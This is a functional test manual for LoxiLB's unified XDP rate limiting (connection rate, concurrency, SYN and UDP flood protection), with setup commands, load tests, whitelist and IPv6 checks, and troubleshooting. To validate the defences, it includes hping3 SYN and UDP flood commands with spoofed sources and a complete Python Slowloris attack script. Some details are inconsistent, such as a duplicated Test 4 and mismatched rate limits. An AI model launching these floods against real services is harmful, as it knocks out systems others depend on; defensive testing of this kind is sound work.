# Unified Security Rate Limiting - Connection Rate Limiting (P0-6) - Functional Test Manual

## Overview
This manual provides step-by-step procedures to test connection rate limiting functionality with real traffic as part of the unified security rate limiting system.

**Architecture:** P0-5 (SYN Flood) + P0-6 (Connection Rate) + P0-7 (UDP Flood) - Unified XDP Layer
**Build Flag:** `HAVE_DP_SECURITY_RATE_LIMIT`
**Performance:** <2µs overhead per packet at XDP layer

**Test Environment:**
- LoxiLB instance with unified security rate limiting enabled
- Traffic generator (wrk, ab, custom scripts)
- Backend service (nginx, apache, or simple TCP server)
- Monitoring tools (netstat, ss, tcpdump, bpftool)

**Key Features Tested:**
- Per-source-IP connection rate limiting (P0-6)
- Concurrent connection limiting (P0-6)
- IPv4 and IPv6 support
- Whitelist IP bypass (integrated with P0-7 IP filter)
- Runtime threshold configuration (version-based cache)
- Multi-layer protection (SYN flood + connection rate + UDP flood)

---

## Test 1: Basic Connection Rate Limiting

### Objective
Verify that excessive connection attempts are blocked when rate limit is exceeded.

### Setup
```bash
# 1. Configure LoxiLB with connection rate limiting only (SYN flood disabled)
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=200

# 2. Verify configuration
loxicmd get securityrate

# Expected output:
# status   synEnabled connRateEnabled ratePerSec concurrentLimit connBlocked connPassed
# enabled  false      true            50         200             0           0
```

### Test Procedure

#### Step 1: Generate Normal Traffic (Below Rate Limit)
```bash
# Send 30 connections per second (below limit)
ab -n 300 -c 10 -t 10 http://10.10.10.254:2020/

# Check statistics
loxicmd get securityrate
```

**Expected Result:**
- `connPassed` increases
- `connBlocked` remains 0
- All requests complete successfully

#### Step 2: Generate High Rate (Exceed Rate Limit)
```bash
# Send 100+ connections per second (above limit)
ab -n 1000 -c 100 http://10.10.10.254:2020/

# Check statistics immediately
loxicmd get securityrate
```

**Expected Result:**
- `connBlocked` counter increases
- `connPassed` increases but at limited rate (~50/sec)
- Some requests fail or timeout

#### Step 3: Sustained Load Test
```bash
# Use wrk for sustained load
wrk -t 10 -c 200 -d 30s http://10.10.10.254:2020/

# Monitor in real-time
watch -n 1 'loxicmd get securityrate'
```

**Expected Result:**
- Connection rate stabilizes around configured limit
- Backend service remains responsive
- Legitimate users can still connect

### Verification Script
```bash
#!/bin/bash
# test_conn_rate_basic.sh

LOXILB_VIP="10.10.10.254"
LOXILB_PORT=2020

echo "=== Test 1: Normal Traffic (30 conn/sec) ==="
ab -n 300 -c 10 -t 10 http://$LOXILB_VIP/
loxicmd get securityrate
echo ""

echo "=== Test 2: High Rate (100 conn/sec) ==="
ab -n 1000 -c 100 http://$LOXILB_VIP/
loxicmd get securityrate
echo ""

echo "=== Test 3: Sustained Load ==="
wrk -t 5 -c 100 -d 10s http://$LOXILB_VIP/
loxicmd get securityrate
echo ""

echo "=== Test Complete ==="
```

---

## Test 2: Concurrent Connection Limiting

### Objective
Verify that concurrent connection limit prevents resource exhaustion.

### Setup
```bash
# Configure with concurrent limit
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=100 \
  --concurrentLimit=50

loxicmd get securityrate
```

### Test Procedure

#### Step 1: Establish Connections Below Limit
```bash
# Open 30 concurrent connections (below limit)
ab -n 30 -c 30 -s 10 http://10.10.10.254:2020/slow_endpoint

# Monitor
watch -n 1 'loxicmd get securityrate; ss -ant | grep ESTABLISHED | wc -l'
```

**Expected Result:**
- All 30 connections accepted
- `concurrentBlocked` remains 0

#### Step 2: Exceed Concurrent Limit
```bash
# Open 100 concurrent connections (above limit)
ab -n 100 -c 100 -s 10 http://10.10.10.254:2020/slow_endpoint &

# Monitor concurrent connections
watch -n 1 'loxicmd get securityrate; ss -ant | grep ESTABLISHED | wc -l'
```

**Expected Result:**
- `concurrentBlocked` counter increases
- ESTABLISHED connections capped around 50
- New connections blocked until existing ones close

#### Step 3: Connection Recovery
```bash
# Wait for connections to close
sleep 15

# Try new connections
ab -n 10 -c 10 http://10.10.10.254:2020/

# Check statistics
loxicmd get securityrate
```

**Expected Result:**
- New connections accepted after old ones close
- Concurrent limit is enforced dynamically

### Test Script for Concurrent Limit
```python
#!/usr/bin/env python3
# test_concurrent_limit.py

import socket
import threading
import time

def long_connection(host, port, duration):
    """Hold a connection open for specified duration"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((host, port))
        sock.send(b"GET / HTTP/1.1\r\nHost: test\r\n\r\n")
        time.sleep(duration)
        sock.close()
        return True
    except Exception as e:
        print(f"Connection failed: {e}")
        return False

def test_concurrent_limit(host, port, num_connections, duration):
    """Test concurrent connection limit"""
    threads = []
    
    print(f"Opening {num_connections} concurrent connections...")
    for i in range(num_connections):
        t = threading.Thread(target=long_connection, args=(host, port, duration))
        t.start()
        threads.append(t)
        time.sleep(0.1)  # Slight delay between connections
    
    print(f"Waiting for connections to complete...")
    for t in threads:
        t.join()
    
    print("Test complete")

if __name__ == "__main__":
    # Test with 100 concurrent connections (limit is 50)
    test_concurrent_limit("10.10.10.254", 2020, 100, 10)
```

---

## Test 3: Unified Protection (SYN Flood + Connection Rate + UDP Flood)

### Objective
Test all three protections working together in unified architecture.

**Integration:** Single XDP entry point with shared state tracking
**Performance:** <2µs total overhead for all three protections combined

### Setup
```bash
# Configure all three protections simultaneously
loxicmd create securityrate \
  --synEnabled=true \
  --synThreshold=100 \
  --cookieThreshold=50 \
  --connRateEnabled=true \
  --ratePerSec=100 \
  --concurrentLimit=200 \
  --udpEnabled=true \
  --udpPktThreshold=1000 \
  --udpBandwidthThreshold=104857600

loxicmd get securityrate
```

### Test Procedure

#### Step 1: SYN Flood Attack
```bash
# Terminal 1: Launch SYN flood
hping3 -S -p 80 --flood 10.10.10.254:2020 &
SYN_PID=$!

# Terminal 2: Monitor unified statistics
watch -n 1 'loxicmd get securityrate'

# Stop after 10 seconds
sleep 10
kill $SYN_PID
```

**Expected Result:**
- `synBlocked` increases
- SYN flood protection activates independently
- Connection rate and UDP stats remain unaffected

#### Step 2: Connection Flood Attack (After SYN Flood)
```bash
# Launch connection flood
ab -n 5000 -c 200 http://10.10.10.254:2020/

# Monitor
loxicmd get securityrate
```

**Expected Result:**
- `connBlocked` increases
- Connection rate limiting activates
- Both SYN and connection protections work independently
- Unified statistics show all protection layers

#### Step 3: UDP Flood Attack (P0-7 Integration)
```bash
# Terminal 1: Launch UDP flood
hping3 --udp -p 53 --flood 10.10.10.254:2020 &
UDP_PID=$!

# Terminal 2: Monitor
watch -n 1 'loxicmd get securityrate'

# Stop after 10 seconds
sleep 10
kill $UDP_PID
```

**Expected Result:**
- `udpBlocked` increases (P0-7 statistics)
- `udpBytesBlocked` tracks bandwidth
- UDP flood protection activates independently
- All three protections coexist without interference

#### Step 4: Combined Multi-Protocol Attack
```bash
# Terminal 1: SYN flood
hping3 -S -p 2020 --flood --rand-source 10.10.10.254 &

# Terminal 2: Connection flood
ab -n 10000 -c 500 http://10.10.10.254:2020/ &

# Terminal 3: UDP flood
hping3 --udp -p 53 --flood --rand-source 10.10.10.254 &

# Terminal 4: Legitimate client
for i in {1..20}; do
  curl -s -o /dev/null -w "Status: %{http_code} Time: %{time_total}s\n" \
    http://10.10.10.254:2020/
  sleep 1
done

# Stop attacks
killall hping3 ab
```

**Expected Result:**
- All three protections activate simultaneously
- `synBlocked`, `connBlocked`, and `udpBlocked` all increase
- Legitimate client can still access service
- Multi-layer unified protection is effective
- Total overhead remains <2µs per packet

---

## Test 4: Whitelist Bypass for Connection Rate (Integrated with P0-7)

### Objective
Verify that whitelisted IPs bypass connection rate limiting through integrated IP filter.

**Integration Pattern:** Uses same `ip_whitelist_map` (LPM_TRIE) as P0-5 SYN flood and P0-7 UDP flood
**Lookup Cost:** ~0.3µs per packet (LPM longest prefix match)
**Bypass Scope:** Whitelisted IPs bypass ALL rate limiting (SYN + Connection + UDP)

### Setup
```bash
# Configure IP whitelist (shared across all protections)
loxicmd create ipfilter \
  --sourceIP=10.0.0.5/32 \
  --action=allow

loxicmd create ipfilter \
  --sourceIP=192.168.100.0/24 \
  --action=allow

# Configure connection rate limiting
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=10 \
  --concurrentLimit=50

# Verify configuration
loxicmd get ipfilter
loxicmd get securityrate
```

### Test Procedure

#### Step 1: SYN Flood Attack
```bash
# Terminal 1: Launch SYN flood
hping3 -S -p 2020 --flood 10.10.10.254 &
SYN_PID=$!

# Terminal 2: Monitor
watch -n 1 'loxicmd get securityrate'

# Stop after 10 seconds
sleep 10
kill $SYN_PID
```

**Expected Result:**
- `synBlocked` increases
- SYN flood protection activates

#### Step 2: Connection Rate Attack (After SYN Flood)
```bash
# Launch connection flood
ab -n 5000 -c 200 http://10.10.10.254:2020/

# Monitor
loxicmd get securityrate
```

**Expected Result:**
- `connBlocked` increases
- Connection rate limiting activates
- Both protections work independently

#### Step 3: Combined Attack
```bash
# Terminal 1: SYN flood
hping3 -S -p 2020 --flood --rand-source 10.10.10.254 &

# Terminal 2: Connection flood
ab -n 10000 -c 500 http://10.10.10.254:2020/ &

# Terminal 3: Legitimate client
for i in {1..20}; do
  curl -s -o /dev/null -w "Status: %{http_code} Time: %{time_total}s\n" \
    http://10.10.10.254:2020/
  sleep 1
done

# Stop attacks
killall hping3 ab
```

**Expected Result:**
- Both `synBlocked` and `connBlocked` increase
- Legitimate client can still access service
- Multi-layer protection is effective

---

## Test 4: Whitelist Bypass for Connection Rate

### Objective
Verify that whitelisted IPs bypass connection rate limiting.

### Setup
```bash
# Configure with whitelist
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=20 \
  --concurrentLimit=50 \
  --whitelistIps="10.0.0.5/32,192.168.100.0/24"

loxicmd get securityrate
```

### Test Procedure

#### Step 1: Attack from Whitelisted IP
```bash
# From 10.0.0.5 (whitelisted)
ssh user@10.0.0.5

# Generate high connection rate (200 conn/sec, way above limit of 10)
ab -n 1000 -c 100 http://10.10.10.254:2020/

# Monitor
loxicmd get securityrate
```

**Expected Result:**
- Whitelisted IP traffic bypasses ALL rate limiting
- `connBlocked` does NOT increase for whitelisted traffic
- `connPassed` increases normally without limit
- All connections from whitelisted IP succeed
- Whitelist check happens BEFORE rate limiting (~0.3µs LPM lookup)
- Same whitelist map used for SYN flood, connection rate, and UDP flood

#### Step 2: Attack from Non-Whitelisted IP
```bash
# From 10.0.0.99 (not whitelisted)
ssh user@10.0.0.99

# Generate high connection rate
ab -n 1000 -c 100 http://10.10.10.254:2020/

# Monitor
loxicmd get securityrate
```

**Expected Result:**
- Non-whitelisted IP IS rate-limited
- `connBlocked` increases as rate exceeds 10 conn/sec
- Connection rate capped at configured limit
- Per-IP tracking in `sec_rate_v4` map (LRU_HASH)

### Verification
```bash
# Check IP filter whitelist configuration
loxicmd get ipfilter --print json | jq '.ipfilterAttr[] | select(.action == "allow")'

# Check XDP whitelist bypass in action
bpftool map dump name ip_whitelist_map

# Verify per-IP state tracking
bpftool map dump name sec_rate_v4 | grep -A 5 "10.0.0"

# Test whitelist with all three protections
# From whitelisted IP:
ssh user@10.0.0.5
hping3 -S -p 2020 --flood 10.10.10.254 &        # SYN flood - should bypass
ab -n 1000 -c 100 http://10.10.10.254:2020/ &       # Connection flood - should bypass  
hping3 --udp -p 53 --flood 10.10.10.254 &     # UDP flood - should bypass

# Monitor - none should be blocked
loxicmd get securityrate
killall hping3 ab
```

---

## Test 5: Real Application Protection (Web Service)

### Objective
Protect web application from connection flood while maintaining availability.

### Setup
```bash
# 1. Deploy web application
docker run -d --name webapp \
  -p 8080:80 \
  -e MAX_CONNECTIONS=1000 \
  nginx

# 2. Configure LoxiLB
loxicmd create lb \
  --tcp=80:10.10.10.254 \
  --endpoints=192.168.1.10:8080

# 3. Enable connection rate limiting
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=100 \
  --concurrentLimit=500
```

### Test Procedure

#### Baseline Performance
```bash
# Benchmark without attack
wrk -t 4 -c 50 -d 30s --latency http://10.10.10.254/

# Record:
# - Requests/sec
# - Latency (avg, p50, p99)
# - Error rate
```

#### Under Attack
```bash
# Terminal 1: Launch attack (5000 conn/sec)
wrk -t 20 -c 1000 -d 60s http://10.10.10.254/ &

# Terminal 2: Legitimate user traffic
wrk -t 2 -c 10 -d 60s --latency http://10.10.10.254/

# Terminal 3: Monitor
watch -n 1 'loxicmd get securityrate'
```

**Expected Result:**
- Legitimate traffic maintains reasonable latency (<200ms p99)
- Attack traffic is rate-limited
- Backend service does not crash
- `connBlocked` increases during attack

---

## Test 6: Slow Connection Attack (Slowloris)

### Objective
Verify protection against slow connection attacks.

### Slowloris Attack Script
```python
#!/usr/bin/env python3
# slowloris_attack.py

import socket
import time
import random

def slowloris_attack(target, port, num_sockets=200):
    """Slowloris attack - open many slow connections"""
    sockets = []
    
    print(f"Starting Slowloris attack against {target}:{port}")
    
    # Open initial connections
    for i in range(num_sockets):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(4)
            sock.connect((target, port))
            sock.send(f"GET / HTTP/1.1\r\n".encode())
            sock.send(f"Host: {target}\r\n".encode())
            sockets.append(sock)
            print(f"Socket {i+1}/{num_sockets} created")
        except Exception as e:
            print(f"Failed to create socket {i+1}: {e}")
    
    print(f"Opened {len(sockets)} connections. Keeping them alive...")
    
    # Keep connections alive by sending partial headers
    try:
        while True:
            for sock in sockets[:]:
                try:
                    sock.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                except:
                    sockets.remove(sock)
            
            print(f"Keeping {len(sockets)} sockets alive...")
            time.sleep(10)
    except KeyboardInterrupt:
        print("Attack stopped")
    finally:
        for sock in sockets:
            try:
                sock.close()
            except:
                pass

if __name__ == "__main__":
    slowloris_attack("10.10.10.254", 2020, 300)
```

### Test Procedure
```bash
# 1. Configure connection rate limiting
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=100

# 2. Launch Slowloris attack
python3 slowloris_attack.py &

# 3. Monitor concurrent connections
watch -n 1 'loxicmd get securityrate; ss -ant | grep ESTABLISHED | wc -l'

# 4. Test legitimate access
curl -v http://10.10.10.254:2020/
```

**Expected Result:**
- Concurrent connections capped at limit (100)
- `concurrentBlocked` increases as attack tries to open more
- Legitimate users can still connect
- Backend service remains responsive

---

## Test 7: Rate Limit Granularity (Per-IP)

### Objective
Verify rate limiting is applied per source IP.

### Test Script
```bash
#!/bin/bash
# test_per_ip_rate_limit.sh

LOXILB_VIP="10.10.10.254"

# Configure rate limit: 10 conn/sec
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=10 \
  --concurrentLimit=100

echo "=== Single IP: 50 requests (should be rate-limited) ==="
ab -n 50 -c 50 http://$LOXILB_VIP:2020/
loxicmd get securityrate

echo ""
echo "=== Multiple IPs: Each sending 10 requests ==="

# Simulate 5 different IPs (requires multiple test machines or NAT)
for ip in 10.0.0.{1..5}; do
  ssh user@$ip "ab -n 10 -c 10 http://$LOXILB_VIP:2020/" &
done
wait

loxicmd get securityrate
```

**Expected Result:**
- Single IP hitting 50 conn/sec gets rate-limited
- Multiple IPs each hitting 10 conn/sec all succeed
- Rate limiting is per-IP, not global

---

## Test 8: Dynamic Threshold Adjustment Under Load

### Objective
Adjust rate limits during active traffic.

### Test Procedure

#### Step 1: Strict Limits
```bash
# Start with strict limits
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=20 \
  --concurrentLimit=50

# Generate traffic
wrk -t 4 -c 100 -d 30s http://10.10.10.254:2020/ &
WRK_PID=$!

# Monitor
watch -n 1 'loxicmd get securityrate'
```

#### Step 2: Relax Limits (Mid-Traffic)
```bash
# While traffic is running, update limits
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=100 \
  --concurrentLimit=200

# Continue monitoring
watch -n 1 'loxicmd get securityrate'

# Wait for wrk to finish
wait $WRK_PID
```

**Expected Result:**
- Configuration updates take effect immediately
- More traffic passes after limit increase
- `connBlocked` rate decreases with higher limits

---

## Test 9: Backend Service Stress Test

### Objective
Verify that connection rate limiting protects backend from overload.

### Setup
```bash
# 1. Deploy limited-capacity backend
docker run -d --name limited-backend \
  -p 8080:80 \
  -e WORKER_PROCESSES=2 \
  -e WORKER_CONNECTIONS=100 \
  nginx

# 2. Configure LoxiLB with protection
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=80
```

### Test Procedure

#### Without Protection (Baseline - will crash backend)
```bash
# Disable protection
loxicmd delete securityrate

# Overload backend
ab -n 10000 -c 500 http://10.10.10.254:2020/

# Check backend health
docker logs limited-backend
docker stats limited-backend
```

**Expected Result (Without Protection):**
- Backend may crash or become unresponsive
- High CPU/memory usage
- Connection errors

#### With Protection
```bash
# Enable protection
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=80

# Restart backend
docker restart limited-backend

# Same overload attempt
ab -n 10000 -c 500 http://10.10.10.254:2020/

# Check backend health
docker logs limited-backend
docker stats limited-backend
loxicmd get securityrate
```

**Expected Result (With Protection):**
- Backend remains healthy
- CPU/memory usage stays reasonable
- Connection rate limited at LoxiLB layer
- `connBlocked` shows protection is active

---

## Test 10: Long-Duration Stress Test

### Objective
Verify stability under sustained attack (24+ hours).

### Test Procedure
```bash
# Configure protection
loxicmd create securityrate \
  --synEnabled=true \
  --synThreshold=200 \
  --cookieThreshold=100 \
  --connRateEnabled=true \
  --ratePerSec=100 \
  --concurrentLimit=500

# Launch sustained attack
nohup wrk -t 20 -c 1000 -d 24h http://10.10.10.254:2020/ > wrk_output.log 2>&1 &

# Monitor every hour
while true; do
  date
  loxicmd get securityrate
  ps aux | grep loxilb | head -1  # Check CPU/memory
  ss -ant | grep ESTABLISHED | wc -l  # Check connections
  echo "---"
  sleep 3600  # 1 hour
done
```

**Expected Result:**
- LoxiLB remains stable (no crash)
- Memory usage does not grow unbounded
- Statistics continue updating accurately
- Protection remains effective throughout test

---

## Performance Benchmarks

### Expected Throughput

| Configuration | Max Throughput | Latency (p99) | CPU Usage |
|--------------|----------------|---------------|-----------|
| No protection | 100,000 req/s | 5ms | 40% |
| Rate limit only | 98,000 req/s | 6ms | 45% |
| SYN + Rate limit | 95,000 req/s | 8ms | 50% |

### Expected Protection Metrics

| Attack Type | Blocked % | Passed % | Service Availability |
|------------|-----------|----------|---------------------|
| Connection flood (5x limit) | 80% | 20% | 99.9% |
| Slowloris (300 sockets) | 67% | 33% | 99.5% |
| Combined attack | 85% | 15% | 99.0% |

---

## Test 11: IPv6 Support

### Objective
Verify connection rate limiting works with IPv6 traffic.

**Implementation:** Separate `sec_rate_v6` map with `struct in6_addr` keys (128-bit)
**Pattern:** Identical to IPv4 but uses IPv6 address structure
**Performance:** Same <2µs overhead as IPv4

### Test Procedure
```bash
# 1. Configure IPv6 service
loxicmd create lb --tcp=[2001:db8::100]:80:...

# 2. Enable unified security rate limiting
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=100

# 3. Test connection rate limiting with IPv6
# From IPv6 client
curl -6 http://[2001:db8::100]/ &
for i in {1..200}; do
  curl -6 -s -o /dev/null http://[2001:db8::100]/ &
done

# 4. Monitor statistics (unified for IPv4 + IPv6)
loxicmd get securityrate

# 5. Check IPv6-specific tracking
bpftool map dump name sec_rate_v6
```

**Expected Result:**
- IPv6 traffic is tracked separately in `sec_rate_v6` map
- Statistics are unified (same counters for IPv4 and IPv6)
- Connection rate limiting applies to IPv6 sources
- `uniqueIps` includes both IPv4 and IPv6 sources
- Whitelist works for both IPv4 and IPv6 (via IP filter LPM_TRIE)

### IPv6 Whitelist Test
```bash
# Add IPv6 whitelist entry
loxicmd create ipfilter \
  --sourceIP=2001:db8:1::5/128 \
  --action=allow

# Test from whitelisted IPv6
ssh user@2001:db8:1::5
for i in {1..200}; do
  curl -6 -s -o /dev/null http://[2001:db8::100]/ &
done

# Monitor - should NOT be rate-limited
loxicmd get securityrate
```

**Expected Result:**
- Whitelisted IPv6 traffic bypasses rate limiting
- `connBlocked` does not increase for whitelisted IPv6
- Whitelist lookup works via LPM_TRIE (supports CIDR notation)

---

## Troubleshooting

### Issue: All Connections Blocked
```bash
# Check if rate limits are too strict
loxicmd get securityrate --print json | jq '.securityrateAttr[0].ratePerSec'
loxicmd get securityrate --print json | jq '.securityrateAttr[0].concurrentLimit'

# Increase limits
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=200 \
  --concurrentLimit=1000

# Verify new limits
loxicmd get securityrate
```

### Issue: Statistics Not Updating
```bash
# Check if unified security rate limiting build flag is enabled
loxilb --version | grep HAVE_DP_SECURITY_RATE_LIMIT

# Check eBPF maps (unified maps for P0-5 + P0-6 + P0-7)
bpftool map show | grep -E "sec_rate_v4|sec_rate_v6|sec_rate_stats|sec_rate_cfg"

# Verify XDP program is loaded
bpftool prog show type xdp
bpftool net show

# Check per-CPU statistics array
bpftool map dump name sec_rate_stats
```

### Issue: Whitelist Not Working
```bash
# Check IP filter whitelist entries (used by all protections)
loxicmd get ipfilter --print json | jq '.ipfilterAttr[] | select(.action == "allow")'

# Verify LPM_TRIE whitelist map
bpftool map dump name ip_whitelist_map

# Check whitelist key format (must match byte-by-byte pattern)
# IPv4: 4 bytes in network order
# IPv6: 16 bytes in network order

# Test whitelist lookup manually
tcpdump -i any -n host 10.0.0.5 -c 10
```

### Issue: Configuration Not Taking Effect
```bash
# Check config version number (runtime config mode)
loxicmd get securityrate --print json | jq '.securityrateAttr[0].version'

# Version should increment on each config update
# If version is 0, config may be uninitialized (will use defaults)

# Check per-CPU config cache
bpftool map dump name security_rate_config_cache

# Force cache reload by deleting and recreating
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --ratePerSec=50 \
  --concurrentLimit=200
```

### Issue: L3/L4 Parsing Failures
```bash
# Check if xf->l34m.valid is set (critical for security rate limiting)
# Invalid parsing causes early return (XDP_PASS without rate limiting)

# Verify packet structure with tcpdump
tcpdump -i any -nn -vvv -c 10

# Check for malformed packets or invalid source IPs
# Source IP 0.0.0.0 or 255.255.255.255 are rejected
tcpdump -i any -n 'src host 0.0.0.0 or src host 255.255.255.255' -c 10
```

### Issue: Performance Degradation
```bash
# Check if all three protections are enabled (may not be needed)
loxicmd get securityrate --print json | \
  jq '.securityrateAttr[0] | {synEnabled, connRateEnabled, udpEnabled}'

# Disable unused protections
loxicmd delete securityrate
loxicmd create securityrate \
  --synEnabled=false \
  --connRateEnabled=true \
  --udpEnabled=false \
  --ratePerSec=100 \
  --concurrentLimit=500

# Check XDP performance metrics
bpftool prog show type xdp --json | jq '.[] | {run_cnt, run_time_ns}'

# Expected overhead: <2µs per packet even with all protections enabled
```

---

## Cleanup

```bash
# Disable unified security rate limiting
loxicmd delete securityrate

# Remove IP filter whitelist entries (if any)
loxicmd get ipfilter --print json | jq -r '.ipfilterAttr[] | select(.action == "allow") | .sourceIP' | \
  while read ip; do
    loxicmd delete ipfilter --sourceIP="$ip"
  done

# Stop all test traffic
killall wrk ab hping3

# Remove test containers
docker stop limited-backend webapp
docker rm limited-backend webapp

# Verify cleanup
loxicmd get securityrate
loxicmd get ipfilter
bpftool map show | grep -E "sec_rate|ip_whitelist"
```

---

## Tools Required

- **wrk**: `apt-get install wrk` or build from source (https://github.com/wg/wrk)
- **ab** (Apache Bench): `apt-get install apache2-utils`
- **hping3**: `apt-get install hping3`
- **netstat/ss**: Built-in on most systems
- **tcpdump**: `apt-get install tcpdump`
- **bpftool**: `apt-get install linux-tools-generic` (for eBPF inspection)
- **jq**: `apt-get install jq` (for JSON parsing)

---

## Notes

**Unified Architecture:**
- P0-5 (SYN Flood) + P0-6 (Connection Rate) + P0-7 (UDP Flood) share same eBPF maps
- Single XDP entry point: `dp_do_security_rate_main_xdp()`
- Per-IP state tracking in `sec_rate_v4` (IPv4) and `sec_rate_v6` (IPv6) LRU_HASH maps
- Unified statistics in `sec_rate_stats` PERCPU_ARRAY map
- Configuration in `sec_rate_cfg` ARRAY map (version-based cache)

**Build Flags:**
- `HAVE_DP_SECURITY_RATE_LIMIT`: Enable unified security rate limiting (required)
- `HAVE_DP_SECURITY_RATE_RUNTIME_CONFIG`: Enable version-based config cache (optional, ~0.05µs overhead)

**Whitelist Integration:**
- Uses same `ip_whitelist_map` (LPM_TRIE) as P0-7 IP filter
- Whitelisted IPs bypass ALL rate limiting (SYN + Connection + UDP)
- Whitelist check happens BEFORE rate limiting (~0.3µs LPM lookup)
- Supports CIDR notation (/24, /32, /128, etc.)

**Performance Characteristics:**
- Connection rate limiting operates at Layer 4 (TCP handshake level)
- Concurrent limit prevents resource exhaustion attacks
- Per-IP rate limiting prevents single source from monopolizing service
- Works with both IPv4 and IPv6
- XDP/eBPF provides <2µs total overhead per packet (all protections combined)
- LRU_HASH provides automatic state eviction (no manual cleanup needed)

**Statistics Map Indices (unified for P0-5 + P0-6 + P0-7):**
- `STAT_SYN_BLOCKED` (0): SYN packets dropped (P0-5)
- `STAT_SYN_PASSED` (1): SYN packets allowed (P0-5)
- `STAT_SYN_COOKIES` (2): SYN cookie activations (P0-5)
- `STAT_CONN_BLOCKED` (3): Connections dropped (P0-6)
- `STAT_CONN_PASSED` (4): Connections allowed (P0-6)
- `STAT_CONCURRENT_BLOCKED` (5): Concurrent limit blocks (P0-6)
- `STAT_UNIQUE_IPS` (6): Unique source IPs tracked
- `STAT_UDP_BLOCKED` (7): UDP packets blocked (P0-7)
- `STAT_UDP_PASSED` (8): UDP packets passed (P0-7)
- `STAT_UDP_BYTES_BLOCKED` (9): UDP bytes blocked (P0-7)
- `STAT_UDP_BYTES_PASSED` (10): UDP bytes passed (P0-7)

**Key Pattern Differences:**
- IPv4: Direct `__u32` key assignment (simple, fast)
- IPv6: `__builtin_memcpy` for `struct in6_addr` (128-bit)
- Whitelist: Byte-by-byte copy to match LPM_TRIE format (P0-7 compatibility)

**Kernel Requirements:**
- Kernel 4.18+ for XDP support
- Kernel 5.2+ for LRU_HASH map type
- Kernel 5.8+ for optimal XDP performance
